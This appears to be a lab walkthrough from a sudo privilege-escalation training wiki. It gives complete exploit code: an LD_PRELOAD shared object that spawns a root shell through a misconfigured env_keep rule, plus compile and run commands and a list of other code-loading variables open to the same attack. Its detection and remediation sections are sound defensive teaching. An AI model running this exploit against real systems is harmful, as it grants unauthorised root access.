# C03 · Station C — `env_keep += "LD_PRELOAD"` · ★★☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Previous:** [[C03-Station-B-Writable-Sudo-Script]] · **Next:** [[C03-Station-D-Sudo-Wildcard-Symlink]]
> **Host:** `hollow-dmz-01` · **Foothold:** `labuser1 : password123` · **Goal:** read `/root/flag.txt`
> **Primitive:** `sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health` — sudo forwards `LD_PRELOAD`, the loader honors it for the non-SUID target, your `.so` constructor runs as root before `main()`.

The sudoers rule looks tight. The script is fine. The problem is one line in `Defaults` that preserves a code-loading environment variable across the privilege transition.

---

## 1. Mission brief

An admin added `env_keep += "LD_PRELOAD"` months ago "to make a dev toolchain work under sudo". The dev toolchain has since been removed. The sudoers line is still there, and `rtr-health` — a tiny system-check binary — is reachable through NOPASSWD.

---

## 2. Recon

Run `sudo -l` and read the **top** of the output, not just the command list:

```bash
sudo -l
```

Expected:

```
Matching Defaults entries for labuser1 on target-sudo:
    env_reset, mail_badpass, secure_path=..., use_pty, env_keep+=LD_PRELOAD

User labuser1 may run the following commands on target-sudo:
    (ALL) NOPASSWD: /usr/sbin/rtr-health
    ... (other rules for other stations)
```

Two things in the Defaults line matter:

| Token | Meaning |
|---|---|
| `env_reset` | sudo scrubs the environment before invoking the target. By default this strips almost every variable the caller set. |
| `env_keep+=LD_PRELOAD` | **Opt `LD_PRELOAD` back in.** Whatever value the caller sets for `LD_PRELOAD` is now forwarded through sudo into the target command's environment. |

Also check the target binary:

```bash
ls -la /usr/sbin/rtr-health
file /usr/sbin/rtr-health
```

Expected:

```
-rwxr-xr-x 1 root root 70320 ... /usr/sbin/rtr-health
/usr/sbin/rtr-health: ELF 64-bit LSB pie executable, x86-64, dynamically linked, ...
```

Two things to confirm:

1. **Not SUID.** Just `0755 root:root`. (A SUID binary would trigger `AT_SECURE=1` and the loader would strip `LD_PRELOAD` regardless of sudo.)
2. **Dynamically linked.** The loader (`ld.so`) is involved at startup, so `LD_PRELOAD` has somewhere to land.

Both boxes checked, the attack lights up.

---

## 3. The flaw (one sentence)

`env_keep += "LD_PRELOAD"` forwards attacker-controlled `LD_PRELOAD` into the target command's environment, and the dynamic loader honors it (because the target is non-SUID), so a preloaded `.so` runs its constructor as root before the target binary's `main()` is reached.

---

## 4. The exploit

**Step 1 — write the shared object source.** The one trap: `unsetenv("LD_PRELOAD")` first. Without it, any `system()` call forks `/bin/sh`, which inherits `LD_PRELOAD`, which loads `pwn.so` again, whose constructor calls `system()` again — exponential fork-bomb until the kernel's OOM killer tears the process tree down. One `unsetenv` eliminates it.

```bash
cat > /tmp/pwn.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void pwn(void) {
    unsetenv("LD_PRELOAD");       /* MANDATORY — see §6 */
    setuid(0);
    system("/bin/bash -p");
}
EOF
```

Token by token:

| Line | What it does |
|---|---|
| `#include <stdlib.h>` | `unsetenv`, `system`. |
| `#include <unistd.h>` | `setuid`. |
| `__attribute__((constructor))` | GCC extension: this function runs when the shared object is loaded, **before** the host program's `main()`. Multiple constructors run in a defined order; one is enough here. |
| `void pwn(void)` | Any name works. Signature must be `void name(void)`. |
| `unsetenv("LD_PRELOAD")` | Remove `LD_PRELOAD` from `environ`. Child processes `fork`'d after this see no `LD_PRELOAD`, so they won't re-load `pwn.so`. |
| `setuid(0)` | Nail the real UID to 0 (sudo already set it; this is paranoid). |
| `system("/bin/bash -p")` | Spawn an interactive root shell. `-p` keeps `euid` where it is (sudo made it 0) — belt-and-braces. |

**Step 2 — compile it as a shared library.**

```bash
gcc -shared -fPIC /tmp/pwn.c -o /tmp/pwn.so
```

| Flag | What it does |
|---|---|
| `-shared` | Produce a shared object (`.so`), not an executable. |
| `-fPIC` | Position-Independent Code — required for shared libraries so the loader can map them at any address. |
| `-o /tmp/pwn.so` | Output path. `/tmp` is fine; the loader just needs to be able to read it. |

**Step 3 — fire it through sudo.**

```bash
sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health
```

What lands:

```
root@hollow-dmz-01:/# id
uid=0(root) gid=0(root) groups=0(root)
root@hollow-dmz-01:/# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

The `rtr-health` binary's actual output ("rtr-health: system OK") never appears — your constructor spawned bash before `main()` was reached, and bash doesn't `exit()` back to let `rtr-health` continue.

---

## 5. Why it works (the mechanic)

Four pieces hand off to each other, each behaving as documented.

1. **Sudo preserves `LD_PRELOAD`.** `Defaults env_keep += "LD_PRELOAD"` tells sudo: when building the target command's environment, keep `LD_PRELOAD` even though `env_reset` is on. Command-line form (`sudo LD_PRELOAD=X cmd`) is accepted because the variable is in `env_keep`.
2. **Sudo transitions to root and `execve`s cleanly.** Before calling `execve`, sudo does `setuid(0); setgid(0);`. The kernel sees that the new UID matches the `execve`-ing process's UID (sudo did the transition itself), so `AT_SECURE` is **not** set in the auxv passed to the new process.
3. **The loader honors `LD_PRELOAD` without `AT_SECURE`.** `ld.so` reads `LD_PRELOAD` from `environ`. Because `AT_SECURE=0` (the target is non-SUID), it loads `/tmp/pwn.so` into the process before resolving `rtr-health`'s own symbols.
4. **The constructor runs first.** `__attribute__((constructor))` functions in all loaded libraries run after relocation but before `main()`. Your `pwn()` fires: scrub `LD_PRELOAD`, `setuid(0)`, `system("/bin/bash -p")`. Root shell. `rtr-health`'s `main` never gets a chance.

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0` | `labuser1` | `gcc` builds `/tmp/pwn.so`. |
| `T+1` | `labuser1` | `sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health` |
| `T+1` | sudo | Policy says yes. `LD_PRELOAD` is in `env_keep`, so it's forwarded. `setuid(0); execve("/usr/sbin/rtr-health", argv, {LD_PRELOAD=/tmp/pwn.so, ...})`. |
| `T+1` | kernel | `AT_SECURE=0` (non-SUID target, UID transition done pre-exec). Launches the process. |
| `T+1` | `ld.so` (root) | Reads `LD_PRELOAD`, loads `/tmp/pwn.so`, runs constructors. |
| `T+1` | `pwn()` (root) | `unsetenv("LD_PRELOAD"); setuid(0); system("/bin/bash -p")`. |
| `T+1` | `/bin/sh -c` (root) | Fork + `execve("/bin/bash", "-p")`. `LD_PRELOAD` is already unset in `environ`, so no recursion. |
| `T+1` | `bash -p` (root) | Interactive prompt. Done. |

---

## 6. Pitfalls

### 6a. Fork-bomb via recursive constructor loading (the classic)

**Do not** omit `unsetenv("LD_PRELOAD")`. Without it:

- Constructor fires → calls `system("...")`
- `system()` forks and `execve`s `/bin/sh -c "..."`
- `/bin/sh` is non-SUID → loader honors `LD_PRELOAD` → loads `pwn.so` again
- `pwn.so` constructor fires in the child → calls `system(...)` again
- Each generation forks N shells; after a few layers the OOM killer is the only thing that stops it
- You'll see your terminal lock up, the container OOM-kill, and `docker ps` show the target stopped. `make reset-sudo` to recover.

One line of C saves the whole thing.

### 6b. Compiling without `-shared` or `-fPIC`

Both flags are required. `gcc /tmp/pwn.c -o /tmp/pwn.so` without `-shared -fPIC` produces either a linker error or an unusable binary. The `.so` extension is convention; the real signal is the `-shared` flag.

### 6c. Using command-line `LD_PRELOAD=` vs. exporting

Two forms both work *when the variable is in `env_keep`*:

```bash
# Form 1 — command line (what we use):
sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health

# Form 2 — export then sudo:
export LD_PRELOAD=/tmp/pwn.so
sudo /usr/sbin/rtr-health
```

Form 2 is equivalent *only* when `env_keep` has `LD_PRELOAD` AND sudo is willing to forward exported env (default: no, since sudo itself is SUID and the kernel strips `LD_PRELOAD` from sudo's own env). On this box, form 1 is the robust one.

Without `env_keep`, neither form works — command-line env assignments on sudo also require the var to be in `env_keep` (or the rule to carry the `SETENV` tag).

### 6d. Thinking "SUID binary" and ignoring it

The whole point of this attack is the target is **not** SUID. If `rtr-health` had been SUID, the kernel would set `AT_SECURE=1`, the loader would strip `LD_PRELOAD`, and the attack would silently fail. The admin's design choice ("make it sudo'd, not SUID") was actually good — until they turned around and added `env_keep` for the same code-loading variable. The two together made the non-SUID safety irrelevant.

### 6e. Other `env_keep` entries worth the same attack

`LD_PRELOAD` is the famous one. The same pattern works for:

| Variable | What it does |
|---|---|
| `LD_LIBRARY_PATH` | Adds directories to the dynamic linker's search path. Hijack a legitimate shared library the target loads. |
| `LD_AUDIT` | Register an audit library that gets a callback for every symbol resolution. Runs arbitrary code. |
| `PYTHONPATH` | If the sudo'd target is a Python script, prepend a dir with a malicious `os.py`. |
| `PERL5LIB`, `RUBYLIB` | Same, for Perl / Ruby. |
| `BASH_ENV` | If the sudo'd target is `/bin/sh` (which on many systems is bash in posix mode), `BASH_ENV` points at a file sourced at startup. Instant RCE. |

Any one of these in `env_keep` is a critical finding.

---

## 7. Blue team: detect

Grep every sudoers file for dangerous `env_keep` entries:

```bash
grep -rE 'env_keep.*\b(LD_PRELOAD|LD_LIBRARY_PATH|LD_AUDIT|PYTHONPATH|PERL5LIB|RUBYLIB|BASH_ENV)\b' \
     /etc/sudoers /etc/sudoers.d/ 2>/dev/null
```

Any match is critical. The CI check is a one-liner; wire it into the nightly compliance scan.

Runtime: auditd on `open` of `/tmp/*.so` with `euid=0` is a strong signal that a root process is loading an attacker-writable library. A loose version:

```
-a always,exit -F arch=b64 -S openat -F euid=0 -F path=/tmp -k root_preload
```

Noisy but worth tuning.

Secondary: review sudoers entries for any binary that is **not** SUID but runs through sudo. Those are the targets `LD_PRELOAD` reaches. If `env_keep` is in play, that pair is exploitable.

---

## 8. Blue team: fix

Immediate:

```bash
# Remove the dangerous env_keep.
sudo sed -i '/env_keep.*LD_PRELOAD/d' /etc/sudoers.d/rtr-c-env
```

Structural:

- **Never add `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `PYTHONPATH`, `PERL5LIB`, `RUBYLIB`, or `BASH_ENV` to `env_keep`.** They are code-loading channels. If a specific workflow needs an env var preserved, use a narrowly-scoped `Defaults!cmd env_keep = "SAFE_VAR"` (tagged syntax) for a **safe** variable only.
- **Prefer setting the env inside a wrapper.** If the sudo'd command really needs `FOO=bar`, write a wrapper script that sets it from a trusted source:
  ```bash
  #!/bin/bash
  # /usr/local/sbin/with-dev-lib.sh
  export DEV_LIB_PATH=/usr/share/dev-tool/lib
  exec /usr/sbin/rtr-health "$@"
  ```
  Grant sudo on the wrapper. The caller cannot influence the env the wrapper builds.
- **Audit `Defaults` lines whenever they change.** A git diff of `/etc/sudoers.d/` on every config-management run, with alerts on new `env_keep` entries, kills this bug class at planting time.

---

## 9. What you learned

- **`env_reset` is a safety net; `env_keep` bypasses it per variable.** The minute you add a *code-loading* variable to `env_keep`, you've handed the user the ability to run code as root through any sudo'd non-SUID binary. The safety was in `env_reset` before you touched it.
- **AT_SECURE is the loader's privilege boundary.** It's set when the kernel thinks "this process is more privileged than the one that called `execve`" — SUID, file-capabilities, LSM-mediated transitions. When `AT_SECURE=1`, the loader strips every dangerous environment variable. **Non-SUID sudo targets never trip `AT_SECURE`.**
- **Mandatory `unsetenv` in LD_PRELOAD exploits.** The fork-bomb is a rite of passage; don't repeat it. One line of C in the constructor — file it away.
- **Every code-loading var is equivalent in intent.** `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `PYTHONPATH`, `PERL5LIB`, `RUBYLIB`, `BASH_ENV` — any of them in `env_keep` is a critical finding. Compare [[C01-Station-E-Shared-Object-Hijack]] for the SUID variant (writable `RPATH` directory, loader honors it for a different reason).
- **The audit is a one-liner.** The grep in §7 catches every instance of this bug class in `/etc/sudoers*`. If you adopt one rule from this chapter, make it that.

---

> Next: [[C03-Station-D-Sudo-Wildcard-Symlink]] — the rule is tight, the env is clean, the binary is harmless. The *pattern it matches against* is the hole.
> Related: [[C01-Station-E-Shared-Object-Hijack]] · [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
